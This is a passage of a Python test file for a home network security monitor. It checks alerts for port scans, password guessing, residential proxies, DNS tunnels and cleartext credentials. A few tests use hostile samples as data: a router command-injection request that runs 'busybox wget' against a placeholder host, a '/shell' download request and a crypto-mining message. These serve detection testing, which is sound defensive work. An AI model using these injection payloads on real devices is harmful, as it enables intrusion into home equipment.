        # Real capture: a scanner sends 9 bytes UDP to RustDesk (21116), the server answers 4 bytes 0.07 ms later.
        # Its internet use is blocked in the FRITZ!Box, which drops the answer without a trace (no RST as with TCP).
        self.app.registry.update_hosts([{"ip": "192.168.178.10", "mac": "02:00:00:00:01:0a", "name": "DiskStation",
                                         "offline": True}])
        for i in range(3):
            self.pkt(False, 21116, "45.148.10.122", 29893 + i, data=b"x" * 9, proto="udp")
            self.pkt(True, 21116, "45.148.10.122", 29893 + i, data=b"y" * 4, proto="udp")
            self.pkt(False, 21117, "77.90.185.243", 40000 + i, 0x02)  # TCP too, if a box ever answers it
            self.pkt(True, 21117, "77.90.185.243", 40000 + i, 0x12)
            self.flush()
        self.assertEqual(self.alerts(), [])
        # Internet back on: now its answers go out, so the access counts
        self.app.registry.update_hosts([{"ip": "192.168.178.10", "mac": "02:00:00:00:01:0a", "name": "DiskStation",
                                         "offline": False}])
        self.pkt(False, 21116, "45.148.10.122", 30000, data=b"x" * 9, proto="udp")
        self.pkt(True, 21116, "45.148.10.122", 30000, data=b"y" * 4, proto="udp")
        self.flush()
        self.assertEqual([r for r, _ in self.alerts()], ["suspicious_ip"])

    def test_ttl(self):
        from cyberhomeguard import packets
        p = sim.tcp(sim.ROUTER, self.NAS, "45.148.10.122", 1, "192.168.178.10", 2, b"", 4, ttl=63)
        self.assertEqual(packets.ttl(1, p), 63)
        self.assertEqual(packets.ttl(1, sim.tcp(sim.ROUTER, self.NAS, "2a00::1", 1, "2a00::2", 2)), 52)
        self.assertIsNone(packets.ttl(1, b"\x00" * 10))

    def test_own_connection_is_certain(self):
        self.pkt(True, 40100, "77.90.185.243", 16631, 0x02)
        self.flush()
        self.assertIn("Hat selbst eine Verbindung", self.alerts()[0][1])

    def test_missed_handshake_uses_ports_and_learned_services(self):
        self.pkt(False, 5001, "77.90.185.243", 16631, 0x18, b"x" * 50)  # service port in the house
        self.pkt(True, 5001, "77.90.185.243", 16631, 0x18, b"y" * 50)
        self.flush()
        self.assertIn("von außen mit Port 5001", self.alerts()[0][1])
        self.assertNotIn("reachable", [r for r, _ in self.alerts()])  # only with a handshake seen
        self.app.store.x("DELETE FROM alert")
        self.pkt(False, 7777, "9.9.9.1", 50001, 0x02)  # unknown service, handshake seen: gets learned
        self.pkt(True, 7777, "9.9.9.1", 50001, 0x12)
        self.flush()
        self.pkt(True, 7777, "45.148.10.122", 52000, 0x18, b"z" * 50)  # later in the middle of a connection
        self.flush()
        self.assertIn("von außen mit Port 7777", self.alerts()[-1][1])

    def test_guess_without_handshake(self):
        self.pkt(True, 51000, "77.90.185.243", 443, 0x18, b"x")
        self.flush()
        self.assertIn("vermutlich von hier ausgehend", self.alerts()[0][1])

    def test_late_syn_corrects_direction(self):
        self.pkt(True, 40000, "77.90.185.243", 41000, 0x18, b"x")  # would be "outbound, assumed"
        self.pkt(False, 40000, "77.90.185.243", 41000, 0x02)  # repeated handshake from outside
        self.pkt(True, 40000, "77.90.185.243", 41000, 0x12)
        self.flush()
        self.assertIn("von außen", self.alerts()[0][1])

    def test_udp_unsolicited(self):
        self.pkt(False, 51413, "45.148.10.122", 6881, data=b"d1:ad2", proto="udp")
        self.flush()
        self.assertEqual(self.alerts(), [])  # no answer: noise
        self.pkt(False, 51413, "77.90.185.243", 6881, data=b"d1:ad2", proto="udp")
        self.pkt(True, 51413, "77.90.185.243", 6881, data=b"d1:rd2", proto="udp")
        self.flush()
        self.assertIn("von außen mit Port 51413", self.alerts()[0][1])


class BehaviourAnalysis(unittest.TestCase):
    def setUp(self):
        self.app = make(learn_days=14)
        self.app.registry.update_hosts([{"ip": "192.168.178.60", "mac": "02:00:00:00:01:3c", "name": "Samsung-TV"},
                                        {"ip": "192.168.178.10", "mac": "02:00:00:00:01:0a", "name": "DiskStation"}])
        self.w, self.e, self.ts = sim.World(self.app.engine), self.app.engine, T0

    def pkt(self, last, out, lport, remote, rport, flags=0x10):
        mac, me = bytes([2, 0, 0, 0, 1, last]), f"192.168.178.{last}"
        a, b = (mac, sim.ROUTER) if out else (sim.ROUTER, mac)
        p = sim.tcp(a, b, me, lport, remote, rport, b"", flags) if out else sim.tcp(a, b, remote, rport, me, lport, b"", flags)
        self.e.packet(self.ts, p, len(p), 1)

    def flush(self, secs=10):
        self.ts += secs
        self.e.flush(self.ts)

    def alerts(self, *rules):
        return [(a["rule"], a["domain"]) for a in self.app.store.q("SELECT * FROM alert ORDER BY id") if a["rule"] in rules]

    def learned(self):
        self.app.store.x("UPDATE device SET learn_until=?", self.ts)
        self.app.store.set("ports_since", self.ts - 30 * 86400)
        self.ts += 60

    def tv(self):
        return self.app.store.one("SELECT id FROM device WHERE ip4='192.168.178.60'")["id"]

    def test_scan_of_many_addresses(self):
        for i in range(35):  # NAS (not watched) tries Telnet on 35 addresses, nobody answers
            self.pkt(10, True, 41000 + i, f"81.2.{i}.9", 23, 0x02)
        for i in range(35):  # HTTPS that stays unanswered is everyday life
            self.pkt(10, True, 42000 + i, f"81.3.{i}.9", 443, 0x02)
        for i in range(35):  # dead web servers: normal for a crawler on the NAS, not for the TV
            self.pkt(10, True, 43000 + i, f"81.5.{i}.9", 80, 0x02)
            self.pkt(60, True, 43000 + i, f"81.5.{i}.9", 80, 0x02)
        self.flush(2)
        self.assertEqual(self.alerts("scan"), [])  # too early to say nobody answers
        self.flush(10)
        self.assertEqual(sorted(self.alerts("scan")), [("scan", "Port 23"), ("scan", "Port 80")])
        self.assertEqual(self.app.store.one("SELECT d.hostname name FROM alert a JOIN device d ON d.id=a.device_id "
                                            "WHERE a.domain='Port 80'")["name"], "Samsung-TV")
        a = self.app.store.one("SELECT * FROM alert WHERE rule='scan' AND domain='Port 23'")
        self.assertIn("35 verschiedene Adressen auf Port 23", de(a["text"]))

    def test_scan_gives_few_alerts(self):
        self.w.talk(self.ts, 60, "netflix.com", 0, 0)  # with DNS, so that fixed IPs would stand out
        self.flush()
        self.learned()
        for i in range(40):
            self.pkt(60, True, 41000 + i, f"81.2.{i}.9", 23, 0x02)
        self.flush(20)
        counts = {r["rule"]: r["n"] for r in self.app.store.q("SELECT rule, count(*) n FROM alert GROUP BY rule")}
        self.assertEqual(counts, {"scan": 1, "worm_port": 1, "new_port": 1})
        self.assertEqual(self.app.store.one("SELECT count FROM alert WHERE rule='worm_port'")["count"], 40)

    def test_answered_attempts_are_no_scan(self):
        for i in range(35):
            self.pkt(10, True, 41000 + i, f"81.2.{i}.9", 8080, 0x02)
            self.pkt(10, False, 41000 + i, f"81.2.{i}.9", 8080, 0x12 if i % 2 else 0x14)  # SYN+ACK or RST
        self.flush(20)
        self.assertEqual(self.alerts("scan"), [])  # 17 refused: below the limit

    def test_scan_of_one_address(self):
        for port in range(20, 45):
            self.pkt(60, True, 43000 + port, "81.4.4.4", port, 0x02)
        self.flush(20)
        self.assertEqual(self.alerts("scan"), [("scan", "81.4.4.4")])

    def test_password_guessing(self):
        for i in range(65):
            self.pkt(10, False, 22, "45.1.2.3", 50000 + i, 0x02)
            self.pkt(10, True, 22, "45.1.2.3", 50000 + i, 0x12)
        self.flush()
        self.assertEqual(self.alerts("password_guessing"), [("password_guessing", "Port 22")])
        a = self.app.store.one("SELECT * FROM alert WHERE rule='password_guessing'")
        self.assertIn("65 angenommene Verbindungen von 45.1.2.3 auf Port 22", de(a["text"]))

    def test_many_targets_against_own_normal(self):
        self.w.talk(self.ts, 60, "netflix.com", 0, 0)
        self.flush()
        self.learned()
        tv = self.tv()
        hour = int(self.ts // 3600)
        talk = lambda n, ts: [self.w.talk(ts, 60, f"s{i}.example{i}.org", 0, 0) for i in range(n)]
        start = (hour + 1) * 3600
        talk(45, start)  # without history only the fixed limit (150) counts
        self.e.flush(start + 10)
        self.assertEqual(self.alerts("many_targets"), [])
        for h in range(hour - 60, hour):
            self.app.store.x("INSERT INTO traffic(hour,device_id,remotes) VALUES(?,?,5) ON CONFLICT(hour,device_id) "
                             "DO UPDATE SET remotes=5", h, tv)
        self.assertEqual(self.app.rules.usual_targets(tv, start + 3600), 45)  # the hour before counts too
        self.app.store.x("UPDATE traffic SET remotes=0 WHERE hour=?", start // 3600)
        start += 3600
        talk(30, start)  # usually 5: alert from 40 on
        self.e.flush(start + 10)
        self.assertEqual(self.alerts("many_targets"), [])
        talk(45, start + 60)
        self.e.flush(start + 70)
        self.assertEqual(self.alerts("many_targets"), [("many_targets", None)])
        a = self.app.store.one("SELECT * FROM alert WHERE rule='many_targets'")
        self.assertIn("sonst höchstens 5", de(a["text"]))

    def relay(self, start, last=60, server="proxy.example.net", own=0, share=1.0):
        """An hour of a hijacked device: fetches from many targets, passes everything on to one server."""
        import random
        r = random.Random(int(start))
        for i in range(30):
            ts = start + i * 120
            for j in range(3):
                got = r.lognormvariate(0, 1) * .2
                self.w.talk(ts, last, f"shop{i}x{j}.example{i * 3 + j}.org", got, got * .05)
                self.w.talk(ts, last, server, got * .05, got * share)
            if own:
                self.w.talk(ts, last, "netflix.com", own, .1)
            self.e.flush(ts + 20)

    def test_proxy_passes_on_foreign_traffic(self):
        self.w.talk(self.ts, 60, "netflix.com", 0, 0)
        self.flush()
        start = (self.ts // 3600 + 1) * 3600
        self.relay(start, own=30)
        self.e.flush(start + 3610)
        self.assertEqual(self.alerts("residential_proxy"), [])  # one hour can be chance
        self.relay(start + 3600, own=30)
        self.e.flush(start + 7210)
        self.assertEqual(self.alerts("residential_proxy"), [("residential_proxy", "proxy.example.net")])
        a = self.app.store.one("SELECT * FROM alert WHERE rule='residential_proxy'")  # still in the learning phase
        self.assertEqual(a["level"], "critical")
        self.assertIn("aus 90 verschiedenen Netzen", de(a["text"]))
        self.assertIn("an proxy.example.net weitergegeben", de(a["text"]))

    def test_no_proxy_without_passing_on(self):
        start = (self.ts // 3600 + 1) * 3600
        for h in range(3):
            self.relay(start + h * 3600, share=.05)  # many targets, but nothing is passed on
            self.relay(start + h * 3600, last=10, share=6)  # a backup next to it: far more than was fetched
        self.e.flush(start + 3 * 3600 + 10)
        self.assertEqual(self.alerts("residential_proxy"), [])

    def test_proxy_false_alarm_for_own_vpn_exit(self):
        self.app.threats.set_ignore({"proxy.example.net"})
        start = (self.ts // 3600 + 1) * 3600
        for h in range(2):
            self.relay(start + h * 3600)
        self.e.flush(start + 7210)
        self.assertEqual(self.alerts("residential_proxy"), [])

    def test_proxy_server_from_list(self):
        self.app.threats.replace(parse("a", "A", "domains", ["packetsdk.net", "evil.example"]))
        self.w.talk(self.ts, 60, "x7.api-seed.packetsdk.net", 0, 0)  # on both lists: only the clearer finding
        self.w.talk(self.ts, 60, "brightdata.com", 0, 0)  # only the website
        self.w.talk(self.ts, 10, "evil.example", 0, 0)
        self.flush()
        self.assertEqual(self.alerts("residential_proxy", "threat"),
                         [("residential_proxy", "x7.api-seed.packetsdk.net"), ("threat", "evil.example")])
        self.app.threats.set_ignore({"packetsdk.net"})
        self.assertIsNone(self.app.threats.host("x7.api-seed.packetsdk.net"))

    def test_proxy_lookup_blocked_by_filter(self):
        self.e.on_dns(self.ts, "192.168.178.60", "client.earnapp.com", ["0.0.0.0"])
        self.w.talk(self.ts, 60, "netflix.com", 0, 0)
        self.flush()
        self.assertEqual(self.alerts("residential_proxy", "threat"), [])
        self.assertEqual(self.app.store.one("SELECT domain FROM blocked_hit")["domain"], "client.earnapp.com")

    def test_new_port(self):
        self.w.talk(self.ts, 60, "hersteller.example.com", 0, 0, port=8883)
        self.flush()
        tv = self.tv()
        self.assertEqual(self.app.store.q("SELECT port FROM port WHERE device_id=?", tv), [{"port": 8883}])
        self.assertEqual(self.alerts("new_port"), [])  # still learning
        self.learned()
        self.e.behaviour.used = set()  # a new day
        for port in (8883, 443, 5222):
            self.w.talk(self.ts, 60, "hersteller.example.com", 0, 0, port=port)
        self.flush()
        self.assertEqual(self.alerts("new_port"), [("new_port", "Port 5222")])
        self.assertEqual({r["port"] for r in self.app.store.q("SELECT port FROM port")}, {443, 5222, 8883})

    def test_new_port_waits_for_devices_from_before(self):
        self.app.store.x("UPDATE device SET learn_until=0")  # learned long ago, but ports are new in this version
        self.w.talk(self.ts, 60, "hersteller.example.com", 0, 0, port=5222)
        self.flush()
        self.assertEqual(self.alerts("new_port"), [])
        self.assertIsNotNone(self.app.store.get("ports_since"))

    def test_upload_to_new_target(self):
        self.w.talk(self.ts, 60, "cloud.example.com", 0, 1)
        self.flush()
        self.learned()
        self.w.talk(self.ts, 60, "cloud.example.com", 0, 30)  # known target: the hourly limit decides
        self.w.talk(self.ts, 60, "upload.fremd.example", 0, 12)
        self.flush()
        self.assertEqual(self.alerts("upload_new_target"), [])
        self.w.talk(self.ts, 60, "upload.fremd.example", 0, 12)
        self.flush()
        self.assertEqual(self.alerts("upload_new_target"), [("upload_new_target", "fremd.example")])
        self.w.talk(self.ts, 60, "upload.fremd.example", 0, 5)
        self.flush()
        self.assertEqual(self.app.store.one("SELECT count FROM alert WHERE rule='upload_new_target'")["count"], 1)

    def test_unanswered_targets_are_folded(self):
        from cyberhomeguard.web import fold_unanswered
        z = lambda d, down=0: {"domain": d, "up": 60, "down": down, "conns": 1, "dns": 0, "threat": None, "hosts": [d]}
        rows = [z("netflix.com", 500)] + [z(f"103.1.1.{i}") for i in range(6)] + [z("9.9.9.9", 50)]
        out = fold_unanswered(rows)
        self.assertEqual([r["domain"] for r in out], ["netflix.com", "9.9.9.9", "~unanswered|6"])
        self.assertEqual(label(out[-1]["domain"], "de"), "6 Adressen ohne Antwort")
        self.assertEqual(fold_unanswered(rows[:3]), rows[:3])

    def test_learning_phase_of_the_installation(self):
        from cyberhomeguard.web import Api
        api = Api(self.app)
        self.assertEqual(api.learning_days(), 14)  # nothing seen yet
        self.app.store.x("UPDATE device SET first_seen=?", time.time() - 10.5 * 86400)
        self.w.talk(self.ts, 60, "netflix.com", 0, 0)
        self.flush()
        self.app.store.x("UPDATE device SET first_seen=?", time.time() - 10.5 * 86400)
        self.assertEqual(api.learning_days(), 4)
        self.app.store.x("UPDATE device SET first_seen=?", time.time() - 20 * 86400)
        self.assertEqual(api.learning_days(), 0)

    def test_profile(self):
        from cyberhomeguard.web import Api
        self.w.talk(self.ts, 60, "netflix.com", 0, 2, port=8883)
        self.flush()
        p = Api(self.app).profile(self.app.store.one("SELECT * FROM device WHERE id=?", self.tv()))
        self.assertEqual((p["watched"], p["targets"], p["targets_limit"], p["ports"], p["upload_limit"]),
                         (True, None, 150, [8883], 50e6))


class Details(unittest.TestCase):
    NAS = Direction.NAS

    def setUp(self):
        self.app = make()
        self.app.registry.update_hosts([{"ip": "192.168.178.10", "mac": "02:00:00:00:01:0a", "name": "DiskStation"}])
        self.app.threats.replace(parse("i", "HaGeZi TIF IPs", "ips", [f"45.148.10.{i}" for i in range(1, 9)]))
        from cyberhomeguard.ipinfo import AsnDb
        self.app.asn = AsnDb.parse(["1.0.0.0\t1.0.0.255\t13335\tUS\tCLOUDFLARENET\n", "45.148.10.0\t45.148.10.255\t48090\tNL\tTECHOFF  SRV\n",
                                    "2a00:1450::\t2a00:1450:ffff:ffff:ffff:ffff:ffff:ffff\t15169\tDE\tGOOGLE\n", "kaputt\n",
                                    "9.0.0.0\t9.0.0.9\t0\tNone\tNot routed\n"])
        self.ts = time.time()
        self.d = Direction.pkt.__get__(self)

    pkt = Direction.pkt

    def scans(self, n, offset=0):
        for i in range(n):
            self.ts += 60
            ip, sp = f"45.148.10.{i + 1 + offset}", 50000 + i + int(self.ts) % 7 * 100
            self.pkt(False, 5001, ip, sp, 0x02)
            self.pkt(True, 5001, ip, sp, 0x12)
            self.pkt(False, 5001, ip, sp, 0x18, b"GET / HTTP/1.1\r\n\r\n")
            self.app.engine.flush(self.ts + 5)

    def test_grouped_with_details_and_evidence(self):
        import os
        self.scans(6)
        rows = self.app.store.q("SELECT * FROM alert WHERE rule='suspicious_ip' ORDER BY id")
        self.assertEqual([(r["domain"], r["count"]) for r in rows], [("Port 5001", 6)])  # one alert per port
        evs = json.loads(rows[0]["details"])["events"]
        self.assertEqual(len({e["remote"] for e in evs}), 6)
        self.assertEqual({r["incident"] for r in self.app.store.q("SELECT incident FROM alert")}, {rows[0]["incident"]})
        ev = evs[0]
        self.assertEqual((ev["direction"], ev["sure"], ev["answer"], ev["local_port"], ev["proto"]), ("in", True, "accepted", 5001, "TCP"))
        self.assertEqual(json.loads(rows[0]["details"])["list"], "HaGeZi TIF IPs")
        b = self.app.store.q("SELECT * FROM evidence")
        self.assertEqual(len(b), 6)
        data = open(os.path.join(self.app.data_dir, "evidence", b[0]["file"]), "rb").read()
        r = P.PcapReader(io.BytesIO(data).read)
        pk = list(r)
        self.assertEqual(len(pk), 3)
        self.assertNotIn(b"GET /", data)  # headers only
        self.assertEqual(pk[2][2] - len(pk[2][1]), len(b"GET / HTTP/1.1\r\n\r\n"))

    def test_new_incident_after_an_hour_and_repeat_appends(self):
        self.scans(1)
        self.scans(1)
        self.ts += 7200
        self.scans(1, offset=1)
        rows = self.app.store.q("SELECT * FROM alert WHERE rule='suspicious_ip'")
        self.assertEqual(len(rows), 1)  # same port within 24 h: event appended, no new alert
        self.assertEqual(len(json.loads(rows[0]["details"])["events"]), 3)
        dev = self.app.store.one("SELECT * FROM device WHERE id=?", rows[0]["device_id"])
        self.app.rules._alert("upload", dev, None, "x", self.ts + 60)
        v = {r["incident"] for r in self.app.store.q("SELECT incident FROM alert")}
        self.assertEqual(len(v), 2)  # new incident: the old one started more than two hours ago

    def test_same_rule_joins_open_incident(self):
        self.scans(1)
        dev = self.app.store.one("SELECT * FROM device WHERE id=(SELECT device_id FROM alert LIMIT 1)")
        self.app.rules._alert("tracker", dev, "a.example", "x", self.ts + 60)
        self.app.rules._alert("tracker", dev, "b.example", "x", self.ts + 5 * 3600)
        self.assertEqual(len({r["incident"] for r in self.app.store.q("SELECT incident FROM alert WHERE rule='tracker'")}), 1)
        self.app.store.x("UPDATE alert SET state='seen' WHERE rule='tracker'")
        self.app.rules._alert("tracker", dev, "c.example", "x", self.ts + 10 * 3600)
        self.assertEqual(len({r["incident"] for r in self.app.store.q("SELECT incident FROM alert WHERE rule='tracker'")}), 2)

    def test_timeline(self):
        self.scans(2)
        from cyberhomeguard.web import Api
        api = Api(self.app)
        vid = self.app.store.one("SELECT incident FROM alert WHERE rule='suspicious_ip'")["incident"]
        inc = api.get_incident({"id": vid})
        self.assertTrue(any(r["hit"] for r in inc["timeline"]))
        c = next(x for x in inc["remotes"] if x["value"] == "45.148.10.1")
        self.assertEqual((c["asn"], c["operator"], c["country"], c["list"]), (48090, "TECHOFF SRV", "NL", "HaGeZi TIF IPs"))
        self.assertIn("sudo netstat", " ".join(b["command"] for g in inc["guidance"] for b in g["commands"]))
        self.assertFalse(any("{" in s for g in inc["guidance"] for s in g["steps"]))
        name, path = api.evidence({"d": str(inc["device"]["id"]), "i": "45.148.10.1"})
        self.assertTrue(name.endswith(".pcap"))

    def test_asn(self):
        a = self.app.asn
        self.assertEqual(a.lookup("1.0.0.7")["asn"], 13335)
        self.assertEqual(a.lookup("2a00:1450::5")["country"], "DE")
        for none in ("1.0.1.0", "9.0.0.1", "quatsch", "0.0.0.1"):
            self.assertIsNone(a.lookup(none), none)

    def test_playbook_skips_unknown(self):
        from cyberhomeguard import playbook
        r = playbook.render("suspicious_ip", {"ip": "1.2.3.4", "lport": None}, "de")
        self.assertTrue(all("{" not in s and "None" not in s for s in r["steps"]))
        self.assertFalse(any("lport" in b["command"] or ":None" in b["command"] for b in r["commands"]))

    def test_mail_details_and_quiet_followups(self):
        sent = []

        class M:
            alert = report = None
            ready, name = True, "m"
        m = M()
        m.alert = sent.append
        self.app.modules.append(m)
        self.app.store.set("values", {})
        self.app.cfg["web"]["address"] = "http://hw.lan:8090/"
        from cyberhomeguard.module.mail import detail_lines
        self.scans(3)
        self.assertEqual([a["rule"] for a in sent], ["suspicious_ip"])  # follow-up alerts of the same incident without mail
        lines = "\n".join(detail_lines(sent[0], "de"))
        self.assertRegex(lines, r"eingehend, 45\.148\.10\.1, Port 50\d+, am Gerät 5001")
        self.assertIn("AS48090 TECHOFF SRV, NL", lines)
        self.assertIn("Details: http://hw.lan:8090/#incident-", lines)
        self.assertIn("Nächster Schritt:", lines)


class Payload(unittest.TestCase):
    def setUp(self):
        self.app = make()
        self.app.registry.update_hosts([{"ip": "192.168.178.73", "mac": "02:00:00:00:01:49", "name": "Kamera-Hof"},
                                        {"ip": "192.168.178.24", "mac": "02:00:00:00:01:18", "name": "iPhone"}])
        self.w = sim.World(self.app.engine)
        for last in (73, 24):  # get to know first, then it is analysed
            self.w.talk(T0, last, "start.example", 0, 0)
        self.app.engine.flush(T0 + 10)
        self.ts = T0 + 60

    def send(self, data, port=80, answer=b"", last=73, name="ziel.example.org", **k):
        self.ts += 60
        self.w.plain(self.ts, last, name, port, data, answer, **k)
        self.app.engine.flush(self.ts + 10)

    def rules(self):
        return {a["rule"] for a in self.app.store.q("SELECT rule FROM alert")}

    def facts(self, kind):
        return {label(r["value"], "de") for r in self.app.store.q("SELECT value FROM insight WHERE kind=?", kind)}

    def dump(self):
        return "\n".join(self.app.store.db.iterdump())

    def test_passwords_found_but_never_stored(self):
        cases = [
            (b"GET /a?user=x&pwd=SUPERGEHEIM HTTP/1.1\r\nHost: z\r\n\r\n", 80, b""),
            (b"POST /l HTTP/1.1\r\nHost: z\r\n\r\n{\"password\": \"SUPERGEHEIM\"}", 8080, b""),
            (b"GET / HTTP/1.1\r\nAuthorization: Basic U1VQRVJHRUhFSU0=\r\n\r\n", 8081, b""),
            (b"USER cam\r\nPASS SUPERGEHEIM\r\n", 21, b"220 FTP bereit\r\n"),
            (b"\x10\x23\x00\x04MQTT\x04\xc2\x00\x3c\x00\x03cam\x00\x03usr\x00\x0bSUPERGEHEIM", 1883, b""),
        ]
        for i, (data, port, answer) in enumerate(cases):
            self.app.store.x("DELETE FROM alert")
            self.send(data, port, answer, name=f"z{i}.ziel{i}.example")
            self.assertIn("cleartext_password", self.rules(), data)
        for secret in ("SUPERGEHEIM", "U1VQRVJHRUhFSU0"):
            self.assertNotIn(secret, self.dump())
        self.assertIn("MQTT (unverschlüsselt)", self.facts("protocol"))

    def test_no_inspection_for_phones_and_unknown(self):
        self.send(b"GET /a?pwd=abc123 HTTP/1.1\r\nUser-Agent: X\r\n\r\n", last=24)
        self.assertEqual((self.rules(), self.facts("software")), (set(), set()))
        self.app.store.x("UPDATE device SET category='unknown'")
        self.app.store.set("values", {"content_categories": ["unknown"]})
        self.app.engine.choose_deep()
        self.assertEqual(self.app.engine.deep, {})

    def test_split_reordered_and_lost_packets(self):
        e, mac = self.app.engine, bytes([2, 0, 0, 0, 1, 73])
        part = lambda port, d, seq, fl=0x18: e.packet(self.ts, sim.tcp(mac, sim.ROUTER, "192.168.178.73", port, "93.1.1.1", 443, d, fl, seq), 99, 1)
        hello = sim.client_hello("cam.example.org", 1300)
        part(1, b"", 0xFFFFFFFF, 2)  # sequence number wraps around
        part(1, hello[700:], 700)
        part(1, hello[:700], 0)
        part(2, b"", 0, 2)
        part(2, hello[700:], 701)  # start lost: looks like garbage, but must not trigger anything
        part(3, hello[700:], 701)  # joined in the middle
        e.flush(self.ts + 10)
        self.assertEqual(self.rules(), set())
        self.assertEqual(len(self.facts("fingerprint")), 1)

    def test_wrong_protocol_and_mining(self):
        self.send(b"\x7f\x03" + bytes(range(60, 200)), 443)
        self.assertEqual(self.rules(), {"wrong_protocol"})
        self.send(b'{"id":1,"method":"mining.subscribe","params":[]}\n', 3333, name="pool.example.net")
        self.assertIn("malware_pattern", self.rules())
        a = self.app.store.one("SELECT text FROM alert WHERE rule='malware_pattern'")["text"]
        self.assertIn("Krypto-Mining", de(a))
        self.assertIn("crypto mining", render(a, "en"))
        self.assertIn("kopanie kryptowalut", render(a, "pl"))

    def test_worm_command_and_attack_from_outside(self):
        self.send(b"POST /GponForm/diag_Form HTTP/1.1\r\n\r\ndest_host=`busybox wget+http://1.2.3.4/x`", name="opfer.example")
        self.assertIn("malware_pattern", self.rules())
        self.app.store.x("DELETE FROM alert")
        e, mac = self.app.engine, bytes([2, 0, 0, 0, 1, 73])
        for d, fl, seq in ((b"", 2, 9), (b"GET /shell?cd+/tmp;wget+http://x HTTP/1.1\r\n\r\n", 0x18, 10)):
            e.packet(self.ts, sim.tcp(sim.ROUTER, mac, "45.1.1.1", 5000, "192.168.178.73", 80, d, fl, seq), 99, 1)
        e.flush(self.ts + 10)
        self.assertIn("Von außen kam", de(self.app.store.one("SELECT text FROM alert")["text"]))

    def test_personal_data_and_harmless_checks(self):
        for path in (b"/generate_204", b"/connecttest.txt", b"/ncsi.txt"):
            self.send(b"GET " + path + b" HTTP/1.1\r\nHost: x\r\nUser-Agent: Tizen 7.0\r\n\r\n", name="check.example.com")
        self.assertEqual(self.rules(), set())
        self.send(b"GET /v1/a1b2c3d4e5f6a7b8/fw_4.1.bin?mac=02%3A00%3A00%3A00%3A01%3A49&lat=48.7751&ssid=MeinWlan HTTP/1.1\r\n"
                  b"User-Agent: Cam/2.1 SN0012345678901234\r\n\r\n", name="fw.example.net")
        self.assertEqual(self.facts("personal_data"), {"MAC-Adresse", "Standort", "WLAN-Name", "Firmware-Abruf ohne Verschlüsselung"})
        self.assertEqual(self.rules(), {"cleartext_data"})
        self.assertIn("/v1/*/fw_4.1.bin", self.facts("request"))
        self.assertIn("Cam/2.1 *", self.facts("software"))
        for gone in ("MeinWlan", "48.7751", "a1b2c3d4e5f6a7b8", "SN0012345678901234"):
            self.assertNotIn(gone, self.dump())

    def test_new_software_after_learning(self):
        self.app.store.x("UPDATE device SET learn_until=?", self.ts)
        hello = lambda n: sim.client_hello("a.example.org").replace(b"\x00\x02\x13\x01", b"\x00\x02\x13" + bytes([n]))
        self.send(hello(1), 443)
        self.send(hello(2), 443)  # analysis only just began: still getting to know the device
        self.assertNotIn("new_software", self.rules())
        self.app.store.x("UPDATE insight SET first_seen=first_seen-8*86400")
        self.send(hello(2), 443)
        self.assertNotIn("new_software", self.rules())
        self.send(hello(3), 443)
        self.assertIn("new_software", self.rules())

    def test_many_programs_are_no_new_software(self):
        # Reported: "10× Neue Software-Signatur" for a NAS
        hello = lambda n: sim.client_hello("a.example.org").replace(b"\x00\x02\x13\x01", b"\x00\x02\x13" + bytes([n]))
        self.send(hello(1), 443)
        self.app.store.x("UPDATE insight SET first_seen=first_seen-8*86400")
        self.app.store.set("values", {"content_categories": ["phone", "computer", "server"]})
        for n, category in enumerate(("phone", "computer", "server"), 2):
            self.app.store.x("UPDATE device SET learn_until=?, category=?, category_manual=1", self.ts, category)
            self.send(hello(n), 443)
        self.assertNotIn("new_software", self.rules())
        self.assertEqual(self.app.store.one("SELECT count(*) n FROM insight WHERE kind='fingerprint'")["n"], 4)

    def test_dns_tunnel(self):
        e = self.app.engine
        for i in range(80):
            e.on_dns(self.ts + i, "192.168.178.24", f"{i:04x}" + "q7z" * 14 + ".t.tunnel.example", [])
            e.on_dns(self.ts + i, "192.168.178.24", "immer-derselbe-sehr-lange-name-ohne-jede-abwechslung.cdn.example.org", [])
        e.flush(self.ts + 90)
        self.assertEqual([(a["rule"], a["domain"]) for a in self.app.store.q("SELECT * FROM alert")], [("dns_tunnel", "tunnel.example")])

    def test_fuzz(self):
        import random
        r = random.Random(5)
        base = [sim.client_hello("a.example.org", 30), b"GET /a?b HTTP/1.1\r\nAuthorization: Basic x\r\n\r\n", b"\x10\x10\x00\x04MQTT\x04\xc2\x00<",
                b"\x16\x03\x03\x00\x40\x02\x00\x00\x3c\x03\x03" + b"r" * 60, b"\x16\x03\x03\x00\x20\x0b\x00\x00\x1c\x00\x00\x19\x00\x00\x16\x30\x14" + b"\x30" * 20]
        for _ in range(20000):
            st = payload.Stream(r.choice([80, 443, 1883]), "02:00:00:00:01:49", r.random() < .2)
            st.tcp(True, 2, 0, b"")
            st.tcp(False, 2, 0, b"")
            for side in (True, False):
                b = bytearray(r.choice(base)[:r.randrange(1, 200)])
                for _ in range(r.randrange(5)):
                    b[r.randrange(len(b))] = r.randrange(256)
                st.tcp(side, 0x18, 1, bytes(b))
            for kind, value in st.notes:
                self.assertTrue(value.isprintable() and len(value) < 130, value)


class Threads(unittest.TestCase):
    def test_inventory_and_evaluation_do_not_deadlock(self):
        app, count = make(), [0, 0]
        hosts = [{"ip": f"192.168.178.{i}", "mac": f"02:00:00:00:02:{i:02x}", "name": f"g{i}"} for i in range(1, 177)]
        w, end = sim.World(app.engine), time.time() + 3

        def inventory():
            while time.time() < end:
                app.registry.update_hosts(hosts)
                count[0] += 1
                time.sleep(.001)

        def evaluate():
            while time.time() < end:
                w.hour(time.time())
                app.engine.flush(time.time() + 10)
                count[1] += 1
        ts = [threading.Thread(target=f, daemon=True) for f in (inventory, evaluate)]
        [t.start() for t in ts]
        [t.join(10) for t in ts]
        self.assertFalse(any(t.is_alive() for t in ts), f"deadlocked after {count} rounds")
        self.assertGreater(min(count), 3)


class Modes(unittest.TestCase):
    def setUp(self):
        self.app = make(learn_days=1)
        self.fake = with_fake(self.app)
        self.w = sim.World(self.app.engine)
        self.w.talk(T0, 60, "netflix.com", 1, 1)
        self.app.engine.flush(T0 + 10)
        self.app.store.x("UPDATE device SET category='tv'")
        self.dev = self.app.store.one("SELECT * FROM device")["id"]

    def track(self, ts):
        self.w.talk(ts, 60, "log.samsungacr.com", 1, 1)
        self.app.engine.flush(ts + 10)

    def alert(self):
        return self.app.store.one("SELECT * FROM alert ORDER BY id DESC LIMIT 1")

    def test_tracker_only_with_a_connection(self):
        # Reported: AdGuard blocked rtb-config.samsungads.com, the TV still got a tracker alert. Its HTTPS lookup
        # (type 65) is answered emptily, the A lookup with 0.0.0.0; no connection follows.
        e, tv = self.app.engine, "192.168.178.60"
